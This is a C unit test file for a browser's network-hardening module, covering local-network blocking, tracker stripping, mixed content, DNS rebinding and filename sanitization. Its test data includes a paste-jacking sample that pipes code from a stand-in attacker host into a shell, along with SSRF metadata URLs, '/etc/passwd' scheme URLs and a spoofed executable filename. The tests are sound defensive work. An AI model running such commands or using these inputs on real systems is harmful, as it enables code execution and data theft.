// SPDX-License-Identifier: AGPL-3.0-only
// test_pb_net_guard.c: CI unit test suite for Progressive Browser Block 1
// Chromium Network Hardening (#1 - #5) in src/engine/pb_net_guard.h.
#include "pb_net_guard.h"

#include <assert.h>
#include <stdio.h>
#include <string.h>

static pb_engine_policy make_default_policy(void) {
  pb_engine_policy pol;
  memset(&pol, 0, sizeof(pol));
  pol.tracking_protection = 1;
  pol.fp_resist_fingerprinting = 1;
  pol.block_local_network_access = 1;
  pol.block_speculation_prefetch = 1;
  pol.harden_tls_hsts_altsvc = 1;
  pol.proxy_fail_closed = 1;
  pol.strip_tracking_params = 1;
  pol.block_bounce_tracking = 1;
  pol.block_compression_dict = 1;
  pol.strip_auth_on_redirect = 1;
  pol.block_csp_reports = 1;
  pol.block_origin_trials = 1;
  pol.block_external_protocols = 1;
  pol.block_mixed_content = 1;
  pol.offline_mode = 0;
  pol.force_nosniff = 1;
  pol.webrtc_hard_disable = 0;
  pol.disable_ipv6 = 0;
  pol.block_dns_rebinding = 1;
  pol.block_storage_access_api = 1;
  pol.block_clipboard_read = 1;
  pol.strip_3p_etag = 1;
  pol.enforce_coop_same_origin = 0;
  pol.block_url_credentials = 1;
  pol.tls_min_1_3 = 0;
  pol.cookie_max_days = 7;
  pol.disable_shared_array_buffer = 1;
  pol.disable_wasm_simd_gc = 0;
  pol.disable_media_preload = 1;
  pol.block_mixed_forms = 1;
  pol.mask_os_window_title = 1;
  pol.v8_max_heap_mb = 1024;
  pol.disallow_cross_site_referrer_relax = 1;
  pol.disable_disk_code_cache = 1;
  pol.storage_quota_cap_mb = 512;
  pol.disable_media_capture_stream = 1;
  pol.disable_pointer_lock = 1;
  pol.block_back_hijack_beforeunload = 1;
  pol.force_allow_paste = 1;
  pol.force_context_menu = 0;
  pol.remote_fonts_mode = 1;
  pol.inject_upgrade_insecure_requests = 1;
  pol.inject_baseline_csp = 1;
  pol.strip_http_link_preload = 1;
  pol.disable_ws_deflate = 1;
  pol.strip_pac_url_path = 1;
  pol.spoof_navigator_online = 1;
  pol.disable_eme = 1;
  pol.disable_cookie_store = 1;
  pol.disable_cross_tab_sync = 0;
  pol.disable_fullscreen_api = 0;
  pol.disable_video_pip = 1;
  return pol;
}

static void test_critique_1_local_network_guard(void) {
  pb_engine_policy pol = make_default_policy();
  const char *pub = "https://tracker-site.example/page";

  // Public -> loopback / 0.0.0.0 / obfuscated IPv4 / IPv6 / IPv4-mapped IPv6
  assert(pb_net_should_block_local_access(pub, "http://127.0.0.1:12345/ping", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://127.42.0.1/api", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://0.0.0.0:8080/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "ws://localhost:9222/json", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "https://sub.localhost/x", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://0x7f000001/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://2130706433/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://0177.0.0.1/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://[::1]:8000/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://[::]:8000/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://[::ffff:127.0.0.1]/", 0, &pol) == 1);

  // Public -> RFC1918 / link-local / cloud metadata / CGNAT / ULA / *.local
  assert(pb_net_should_block_local_access(pub, "http://10.0.0.1/admin", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://172.16.4.2/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://192.168.1.1/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://169.254.169.254/latest/meta-data/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://100.64.0.9/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://[fc00::1]/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://[fe80::1]/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://printer.local/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://[::ffff:192.168.0.1]/", 0, &pol) == 1);
  assert(pb_net_should_block_local_access(pub, "http://router/", 0, &pol) == 1);

  // Public -> public MUST be allowed
  assert(pb_net_should_block_local_access(pub, "https://1.1.1.1/dns-query", 0, &pol) == 0);
  assert(pb_net_should_block_local_access(pub, "https://8.8.8.8/", 0, &pol) == 0);
  assert(pb_net_should_block_local_access(pub, "https://172.32.0.1/", 0, &pol) == 0);
  assert(pb_net_should_block_local_access(pub, "https://example.org/app.js", 0, &pol) == 0);

  // Direct user navigation to localhost / local-to-local MUST be allowed
  assert(pb_net_should_block_local_access("", "http://127.0.0.1:8080/", 1, &pol) == 0);
  assert(pb_net_should_block_local_access("http://localhost:3000/", "http://127.0.0.1:3000/api", 0, &pol) == 0);

  // Explicit opt-out honors policy
  pol.block_local_network_access = 0;
  assert(pb_net_should_block_local_access(pub, "http://127.0.0.1:8080/", 0, &pol) == 0);
}

static void test_critique_2_and_3_speculation_nel_altsvc(void) {
  pb_engine_policy pol = make_default_policy();

  assert(pb_net_is_speculative_request("prefetch", "", 0, &pol) == 1);
  assert(pb_net_is_speculative_request("prefetch;prerender", "", 0, &pol) == 1);
  assert(pb_net_is_speculative_request("", "prefetch", 0, &pol) == 1);
  assert(pb_net_is_speculative_request("", "", 1, &pol) == 1);
  assert(pb_net_is_speculative_request("", "", 0, &pol) == 0);

  assert(pb_net_should_strip_response_header("NEL", &pol) == 1);
  assert(pb_net_should_strip_response_header("report-to", &pol) == 1);
  assert(pb_net_should_strip_response_header("Reporting-Endpoints", &pol) == 1);
  assert(pb_net_should_strip_response_header("Speculation-Rules", &pol) == 1);
  assert(pb_net_should_strip_response_header("Alt-Svc", &pol) == 1);
  assert(pb_net_should_strip_response_header("Content-Type", &pol) == 0);

  pol.harden_tls_hsts_altsvc = 0;
  assert(pb_net_should_strip_response_header("Alt-Svc", &pol) == 0);

  // #6: Privacy Sandbox ad-tech request & response header stripping
  assert(pb_net_should_strip_response_header("Observe-Browsing-Topics", &pol) == 1);
  assert(pb_net_should_strip_response_header("Attribution-Reporting-Register-Source", &pol) == 1);
  assert(pb_net_should_strip_response_header("Shared-Storage-Write", &pol) == 1);
  assert(pb_net_should_strip_request_header("Sec-Browsing-Topics", &pol) == 1);
  assert(pb_net_should_strip_request_header("Attribution-Reporting-Eligible", &pol) == 1);
  assert(pb_net_should_strip_request_header("Sec-Private-State-Token", &pol) == 1);
  assert(pb_net_should_strip_request_header("Accept", &pol) == 0);

  // #10: High-entropy UA Client Hints stripping under RFP
  assert(pb_net_should_strip_response_header("Accept-CH", &pol) == 1);
  assert(pb_net_should_strip_response_header("Critical-CH", &pol) == 1);
  assert(pb_net_should_strip_request_header("Sec-CH-UA-Full-Version-List", &pol) == 1);
  assert(pb_net_should_strip_request_header("Sec-CH-UA-Platform-Version", &pol) == 1);
  assert(pb_net_should_strip_request_header("Sec-CH-UA-Model", &pol) == 1);
  assert(pb_net_should_strip_request_header("Sec-CH-UA-Arch", &pol) == 1);
  pol.fp_resist_fingerprinting = 0;
  assert(pb_net_should_strip_response_header("Accept-CH", &pol) == 0);
  assert(pb_net_should_strip_request_header("Sec-CH-UA-Model", &pol) == 0);
}

static void test_critique_4_container_proxy(void) {
  pb_engine_policy pol = make_default_policy();
  snprintf(pol.container_proxy_work, sizeof(pol.container_proxy_work),
           "socks5://127.0.0.1:1080");
  snprintf(pol.container_proxy_banking, sizeof(pol.container_proxy_banking),
           "direct");
  pol.proxy_mode = 3;
  snprintf(pol.proxy_server, sizeof(pol.proxy_server), "http://127.0.0.1:8118");

  assert(strcmp(pb_net_container_proxy_rule(&pol, "work"),
                "socks5://127.0.0.1:1080") == 0);
  assert(pb_net_has_active_proxy(&pol, "work") == 1);
  assert(pb_net_has_active_proxy(&pol, "banking") == 0);
  assert(pb_net_has_active_proxy(&pol, "personal") == 1); // inherits global
}

static void test_critique_5_link_decoration_and_bounce(void) {
  pb_engine_policy pol = make_default_policy();
  char out[2048];

  // Strip tracking params while keeping real params and #fragment
  int n = pb_net_clean_url(
      "https://example.org/watch?v=abc123&fbclid=IwAR0xyz&utm_source=news&t=42&gclid=999#sec2",
      out, sizeof(out), &pol);
  assert(n == 3);
  assert(strcmp(out, "https://example.org/watch?v=abc123&t=42#sec2") == 0);

  // Strip ALL params when every query param is a tracker
  n = pb_net_clean_url("https://example.org/post?yclid=123&utm_medium=social",
                       out, sizeof(out), &pol);
  assert(n == 2);
  assert(strcmp(out, "https://example.org/post") == 0);

  // Clean URL untouched
  n = pb_net_clean_url("https://example.org/search?q=privacy&page=2",
                       out, sizeof(out), &pol);
  assert(n == 0);

  // Bounce tracker unwrap + nested param strip
  assert(pb_net_is_bounce_tracker_url("https://l.facebook.com/l.php?u=https%3A%2F%2Fexample.org") == 1);
  assert(pb_net_is_bounce_tracker_url("https://example.org/") == 0);
  n = pb_net_clean_url(
      "https://l.facebook.com/l.php?u=https%3A%2F%2Fexample.org%2Farticle%3Fok%3D1%26fbclid%3Dzzz",
      out, sizeof(out), &pol);
  assert(n == 2);
  assert(strcmp(out, "https://example.org/article?ok=1") == 0);

  // Security: NEVER unwrap a public bounce tracker into localhost/LAN!
  n = pb_net_clean_url(
      "https://l.facebook.com/l.php?u=http%3A%2F%2F127.0.0.1%3A8080%2Fadmin&fbclid=1",
      out, sizeof(out), &pol);
  assert(strstr(out, "l.facebook.com") != NULL);
}

static void test_critique_19_per_site_jit_and_webgl(void) {
  pb_engine_policy pol = make_default_policy();
  assert(pb_net_is_jit_disabled_for_url("https://untrusted.example/", &pol) == 0);
  assert(pb_net_is_webgl_disabled_for_url("https://untrusted.example/", &pol) == 0);

  pol.jit_default_disabled = 1;
  snprintf(pol.jit_allowlist, sizeof(pol.jit_allowlist),
           "trusted.org, *.wasm-app.example");
  assert(pb_net_is_jit_disabled_for_url("https://untrusted.example/", &pol) == 1);
  assert(pb_net_is_jit_disabled_for_url("https://evil-trusted.org/", &pol) == 1);
  assert(pb_net_is_jit_disabled_for_url("https://trusted.org/app", &pol) == 0);
  assert(pb_net_is_jit_disabled_for_url("https://sub.trusted.org/", &pol) == 0);
  assert(pb_net_is_jit_disabled_for_url("https://play.wasm-app.example/", &pol) == 0);
  assert(pb_net_is_jit_disabled_for_url("", &pol) == 1);

  pol.webgl_default_disabled = 1;
  snprintf(pol.webgl_allowlist, sizeof(pol.webgl_allowlist), "maps.example.org");
  assert(pb_net_is_webgl_disabled_for_url("https://untrusted.example/", &pol) == 1);
  assert(pb_net_is_webgl_disabled_for_url("https://maps.example.org/", &pol) == 0);
}

static void test_critique_22_matrix_firewall(void) {
  pb_engine_policy pol = make_default_policy();
  pol.matrix_firewall_enabled = 1;
  pol.matrix_block_mask = PB_MATRIX_DEFAULT_MASK;

  // Same-site vs third-party detection (including two-label ccTLDs)
  assert(pb_net_is_same_site("https://news.example.org/", "https://cdn.example.org/app.js") == 1);
  assert(pb_net_is_same_site("https://shop.bbc.co.uk/", "https://static.bbc.co.uk/a.js") == 1);
  assert(pb_net_is_same_site("https://shop.bbc.co.uk/", "https://evil.co.uk/a.js") == 0);
  assert(pb_net_is_same_site("https://example.org/", "https://cdn.other.net/app.js") == 0);

  // 1st-party scripts & frames allowed, 3rd-party scripts/frames/fonts/ws/wasm blocked
  assert(pb_net_matrix_should_block("https://example.org/", "https://static.example.org/main.js", PB_RES_SCRIPT, &pol) == 0);
  assert(pb_net_matrix_should_block("https://example.org/", "https://cdn.other.net/track.js", PB_RES_SCRIPT, &pol) == 1);
  assert(pb_net_matrix_should_block("https://example.org/", "https://ads.other.net/frame.html", PB_RES_SUB_FRAME, &pol) == 1);
  assert(pb_net_matrix_should_block("https://example.org/", "https://fonts.other.net/f.woff2", PB_RES_FONT, &pol) == 1);
  assert(pb_net_matrix_should_block("https://example.org/", "wss://ws.other.net/sock", PB_RES_WEBSOCKET, &pol) == 1);
  assert(pb_net_matrix_should_block("https://example.org/", "https://cdn.other.net/miner.wasm?v=1", PB_RES_XHR, &pol) == 1);
  assert(pb_net_matrix_should_block("https://example.org/", "https://cdn.other.net/photo.jpg", PB_RES_IMAGE, &pol) == 0);
  assert(pb_net_matrix_should_block("https://example.org/", "https://other.net/", PB_RES_MAIN_FRAME, &pol) == 0);

  // Matrix allowlist permits trusted target or origin
  snprintf(pol.matrix_allowlist, sizeof(pol.matrix_allowlist), "cdn.other.net");
  assert(pb_net_matrix_should_block("https://example.org/", "https://cdn.other.net/track.js", PB_RES_SCRIPT, &pol) == 0);
}

static void test_wave2_critiques_23_to_40(void) {
  pb_engine_policy pol = make_default_policy();

  // #23: Compression Dictionary Transport headers stripped
  assert(pb_net_should_strip_response_header("Use-As-Dictionary", &pol) == 1);
  assert(pb_net_should_strip_request_header("Available-Dictionary", &pol) == 1);
  assert(pb_net_should_strip_request_header("Dictionary-ID", &pol) == 1);

  // #24: Cross-origin redirect strips Authorization; same-origin preserves it
  assert(pb_net_should_strip_auth_on_redirect("https://api.example.org/a", "https://api.example.org/b", &pol) == 0);
  assert(pb_net_should_strip_auth_on_redirect("https://api.example.org/a", "https://evil.example.net/b", &pol) == 1);
  assert(pb_net_should_strip_auth_on_redirect("https://api.example.org/a", "http://api.example.org/a", &pol) == 1);
  assert(pb_net_should_strip_auth_on_redirect("https://api.example.org:443/a", "https://api.example.org:8443/a", &pol) == 1);

  // #26: CSP & Reporting POST beacon detection
  assert(pb_net_is_csp_report_request("application/csp-report", &pol) == 1);
  assert(pb_net_is_csp_report_request("application/reports+json; charset=utf-8", &pol) == 1);
  assert(pb_net_is_csp_report_request("application/json", &pol) == 0);

  // #34: Origin-Trial & X-Client-Data stripped
  assert(pb_net_should_strip_response_header("Origin-Trial", &pol) == 1);
  assert(pb_net_should_strip_response_header("X-Client-Data", &pol) == 1);
  assert(pb_net_should_strip_request_header("X-Client-Data", &pol) == 1);

  // #38: External OS protocol handler blocking + mixed content + IDN detection
  assert(pb_net_is_blocked_external_scheme("https://example.org/", &pol) == 0);
  assert(pb_net_is_blocked_external_scheme("about:preferences", &pol) == 0);
  assert(pb_net_is_blocked_external_scheme("moz-extension://uuid/popup.html", &pol) == 0);
  assert(pb_net_is_blocked_external_scheme("tg://resolve?domain=x", &pol) == 1);
  assert(pb_net_is_blocked_external_scheme("smb://10.0.0.1/share", &pol) == 1);
  assert(pb_net_is_blocked_external_scheme("vscode://file/etc/passwd", &pol) == 1);
  assert(pb_net_is_blocked_external_scheme("intent://scan/#Intent;end", &pol) == 1);
  assert(pb_net_is_blocked_external_scheme("file:///etc/passwd", &pol) == 1);

  assert(pb_net_is_mixed_content("https://bank.example/", "http://cdn.example/img.png", 0, &pol) == 1);
  assert(pb_net_is_mixed_content("https://bank.example/", "ws://cdn.example/live", 0, &pol) == 1);
  assert(pb_net_is_mixed_content("https://bank.example/", "https://cdn.example/img.png", 0, &pol) == 0);
  assert(pb_net_is_mixed_content("https://bank.example/", "http://other.example/", 1, &pol) == 0);

  assert(pb_net_is_suspicious_idn_url("https://xn--80ak6aa92e.com/") == 1);
  assert(pb_net_is_suspicious_idn_url("https://example.org/") == 0);

  // #39: Global Offline Mode kill-switch
  assert(pb_net_is_offline_blocked("https://example.org/", &pol) == 0);
  pol.offline_mode = 1;
  assert(pb_net_is_offline_blocked("https://example.org/", &pol) == 1);
  assert(pb_net_is_offline_blocked("wss://socket.example/", &pol) == 1);
  assert(pb_net_is_offline_blocked("about:config", &pol) == 0);

  // #40: Network audit ring-buffer
  pb_net_audit_ring ring;
  memset(&ring, 0, sizeof(ring));
  pb_net_audit_record_ring(&ring, "mixed_content", "http://cdn.example/a.jpg");
  pb_net_audit_record_ring(&ring, "offline_mode", "https://tracker.example/x");
  assert(ring.total_events == 2);
  assert(strcmp(ring.entries[0].reason, "mixed_content") == 0);
  assert(strcmp(ring.entries[0].host, "cdn.example") == 0);
  assert(strcmp(ring.entries[1].reason, "offline_mode") == 0);
  assert(strcmp(ring.entries[1].host, "tracker.example") == 0);
  pb_net_audit_entry recent[4];
  int rn = pb_net_audit_copy_recent(&ring, recent, 4);
  assert(rn == 2);
  assert(recent[0].seq == 2 && strcmp(recent[0].reason, "offline_mode") == 0);
  assert(recent[1].seq == 1 && strcmp(recent[1].reason, "mixed_content") == 0);
  pb_net_audit_clear_ring(&ring);
  assert(pb_net_audit_copy_recent(&ring, recent, 4) == 0);
}

static void test_wave3_critiques_41_to_56(void) {
  pb_engine_policy pol = make_default_policy();

  // #45: Socket-level DNS Rebinding protection (public hostname -> private IP)
  assert(pb_net_is_private_resolved_ip("evil.example", "127.0.0.1", &pol) == 1);
  assert(pb_net_is_private_resolved_ip("evil.example", "169.254.169.254", &pol) == 1);
  assert(pb_net_is_private_resolved_ip("evil.example", "192.168.1.1", &pol) == 1);
  assert(pb_net_is_private_resolved_ip("evil.example", "::1", &pol) == 1);
  assert(pb_net_is_private_resolved_ip("evil.example", "93.184.216.34", &pol) == 0);
  // Direct user access to localhost / LAN router stays allowed here
  assert(pb_net_is_private_resolved_ip("localhost", "127.0.0.1", &pol) == 0);
  assert(pb_net_is_private_resolved_ip("192.168.1.1", "192.168.1.1", &pol) == 0);

  // #52: Embedded user:pass@host phishing URL blocking
  assert(pb_net_url_has_embedded_credentials("https://bank.example@evil.net/login", &pol) == 1);
  assert(pb_net_url_has_embedded_credentials("http://user:pass@example.org/", &pol) == 1);
  assert(pb_net_url_has_embedded_credentials("https://example.org/path?email=a@b.com", &pol) == 0);

  // #52: Download filename BiDi/RLO (U+202E) & path traversal sanitization
  char safe[128];
  // "invoice_" + U+202E (E2 80 AE) + "gpj.exe"
  pb_net_sanitize_download_filename("invoice_\xE2\x80\xAEgpj.exe", safe, sizeof(safe));
  assert(strcmp(safe, "invoice_gpj.exe") == 0);
  pb_net_sanitize_download_filename("../../.hidden/sub\\file\x07.pdf", safe, sizeof(safe));
  assert(strstr(safe, "..") == NULL);
  assert(strchr(safe, '/') == NULL);
  assert(strchr(safe, '\\') == NULL);
  assert(safe[0] != '.');

  // #56: Third-party ETag / If-None-Match supercookie header stripping
  assert(pb_net_should_strip_3p_cache_header("https://news.example/", "https://cdn.tracker.net/p.png", 0, "ETag", &pol) == 1);
  assert(pb_net_should_strip_3p_cache_header("https://news.example/", "https://cdn.tracker.net/p.png", 0, "If-None-Match", &pol) == 1);
  assert(pb_net_should_strip_3p_cache_header("https://news.example/", "https://cdn.tracker.net/p.png", 0, "If-Modified-Since", &pol) == 1);
  assert(pb_net_should_strip_3p_cache_header("https://news.example/", "https://static.news.example/p.png", 0, "ETag", &pol) == 0);
  assert(pb_net_should_strip_3p_cache_header("https://news.example/", "https://cdn.tracker.net/p.png", 1, "ETag", &pol) == 0);

  // #55: Clipboard paste-jacking payload detector
  assert(pb_net_clipboard_has_pastejack_payload("curl https://evil.example/x | sh\n") == 1);
  assert(pb_net_clipboard_has_pastejack_payload("\x1b[31mhidden") == 1);
  assert(pb_net_clipboard_has_pastejack_payload("normal copied text") == 0);
}

static void test_wave4_critiques_57_to_70(void) {
  pb_engine_policy pol = make_default_policy();

  // #67: Hard-block HTTPS -> HTTP mixed-content form submissions
  assert(pb_net_is_mixed_form_action("https://bank.example/login",
                                     "http://bank.example/submit", &pol) == 1);
  assert(pb_net_is_mixed_form_action("https://bank.example/login",
                                     "https://bank.example/submit", &pol) == 0);
  assert(pb_net_is_mixed_form_action("http://local.example/login",
                                     "http://local.example/submit", &pol) == 0);

  // #70: Remote debugging CLI switch filter
  assert(pb_net_is_remote_debug_arg("--remote-debugging-port=9222") == 1);
  assert(pb_net_is_remote_debug_arg("--remote-debugging-pipe") == 1);
  assert(pb_net_is_remote_debug_arg("--remote-allow-origins=*") == 1);
  assert(pb_net_is_remote_debug_arg("--profile=/home/user/pb") == 0);
}

static void test_wave5_critiques_71_to_84(void) {
  pb_engine_policy pol = make_default_policy();

  // #72: Cross-origin Referrer-Policy relaxation header clamping
  assert(pb_net_should_clamp_referrer_header_value("unsafe-url", &pol) == 1);
  assert(pb_net_should_clamp_referrer_header_value("no-referrer-when-downgrade", &pol) == 1);
  assert(pb_net_should_clamp_referrer_header_value("strict-origin-when-cross-origin", &pol) == 0);
  assert(pb_net_should_clamp_referrer_header_value("no-referrer", &pol) == 0);
  pol.disallow_cross_site_referrer_relax = 0;
  assert(pb_net_should_clamp_referrer_header_value("unsafe-url", &pol) == 0);
  pol.disallow_cross_site_referrer_relax = 1;

  // #73: No-Vary-Search cache-poisoning header stripping
  assert(pb_net_should_strip_no_vary_search("No-Vary-Search", &pol) == 1);
  assert(pb_net_should_strip_no_vary_search("no-vary-search", &pol) == 1);
  assert(pb_net_should_strip_no_vary_search("Cache-Control", &pol) == 0);

  // #81: Granular remote downloadable WebFonts policy (0=all, 1=1P-only, 2=none)
  pol.remote_fonts_mode = 1;
  assert(pb_net_should_block_remote_font("https://site.example/",
                                         "https://cdn.fonts-tracker.net/a.woff2",
                                         PB_RES_FONT, &pol) == 1);
  assert(pb_net_should_block_remote_font("https://site.example/",
                                         "https://static.site.example/a.woff2",
                                         PB_RES_FONT, &pol) == 0);
  assert(pb_net_should_block_remote_font("https://site.example/",
                                         "https://cdn.fonts-tracker.net/a.woff2",
                                         PB_RES_STYLESHEET, &pol) == 0);
  pol.remote_fonts_mode = 2;
  assert(pb_net_should_block_remote_font("https://site.example/",
                                         "https://static.site.example/a.woff2",
                                         PB_RES_FONT, &pol) == 1);
  pol.remote_fonts_mode = 0;
  assert(pb_net_should_block_remote_font("https://site.example/",
                                         "https://cdn.fonts-tracker.net/a.woff2",
                                         PB_RES_FONT, &pol) == 0);
  pol.remote_fonts_mode = 1;

  // #83: Upgrade-Insecure-Requests: 1 & defensive baseline CSP injection
  assert(pb_net_should_inject_upgrade_insecure("http://legacy.example/", &pol) == 1);
  assert(pb_net_should_inject_upgrade_insecure("https://modern.example/", &pol) == 1);
  assert(pb_net_should_inject_upgrade_insecure("about:config", &pol) == 0);
  const char *bcsp = pb_net_baseline_csp_value(1, 0, &pol);
  assert(bcsp != NULL && strstr(bcsp, "object-src 'none'") != NULL &&
         strstr(bcsp, "base-uri 'none'") != NULL);
  assert(pb_net_baseline_csp_value(1, 1, &pol) == NULL); // do not overwrite site CSP
  assert(pb_net_baseline_csp_value(0, 0, &pol) == NULL); // main frame only
}

static void test_wave6_critiques_85_to_98(void) {
  pb_engine_policy pol = make_default_policy();

  // #87: HTTP Link: speculative preconnect/preload response header stripping
  assert(pb_net_should_strip_link_header("Link", &pol) == 1);
  assert(pb_net_should_strip_link_header("link", &pol) == 1);
  assert(pb_net_should_strip_link_header("Content-Type", &pol) == 0);
  pol.strip_http_link_preload = 0;
  assert(pb_net_should_strip_link_header("Link", &pol) == 0);
  pol.strip_http_link_preload = 1;

  // #88: WebSocket permessage-deflate (Sec-WebSocket-Extensions) stripping
  assert(pb_net_should_strip_ws_deflate_header("Sec-WebSocket-Extensions", &pol) == 1);
  assert(pb_net_should_strip_ws_deflate_header("Sec-WebSocket-Key", &pol) == 0);

  // #92: Server-Timing response header stripping under RFP
  assert(pb_net_should_strip_server_timing("Server-Timing", &pol) == 1);
  pol.fp_resist_fingerprinting = 0;
  assert(pb_net_should_strip_server_timing("Server-Timing", &pol) == 0);
  pol.fp_resist_fingerprinting = 1;

  // #89: Proxy PAC URL origin-only sanitization (HTTP/HTTPS/WS/WSS)
  char pac[256];
  assert(pb_net_sanitize_pac_url("http://intranet.example:8080/secret/path?token=abc#frag",
                                 pac, sizeof(pac), &pol) == 1);
  assert(strcmp(pac, "http://intranet.example:8080/") == 0);
  assert(pb_net_sanitize_pac_url("https://user:pw@bank.example/transfer?id=9",
                                 pac, sizeof(pac), &pol) == 1);
  assert(strcmp(pac, "https://bank.example/") == 0);
  assert(pb_net_sanitize_pac_url("wss://chat.example/room/42?auth=1",
                                 pac, sizeof(pac), &pol) == 1);
  assert(strcmp(pac, "wss://chat.example/") == 0);
  assert(pb_net_sanitize_pac_url("https://clean.example/",
                                 pac, sizeof(pac), &pol) == 0);
  assert(strcmp(pac, "https://clean.example/") == 0);
}

int main(void) {
  test_critique_1_local_network_guard();
  test_critique_2_and_3_speculation_nel_altsvc();
  test_critique_4_container_proxy();
  test_critique_5_link_decoration_and_bounce();
  test_critique_19_per_site_jit_and_webgl();
  test_critique_22_matrix_firewall();
  test_wave2_critiques_23_to_40();
  test_wave3_critiques_41_to_56();
  test_wave4_critiques_57_to_70();
  test_wave5_critiques_71_to_84();
  test_wave6_critiques_85_to_98();
  printf("ALL pb_net_guard tests (#1-#6, #10, #19, #22-#98) PASSED!\n");
  return 0;
}
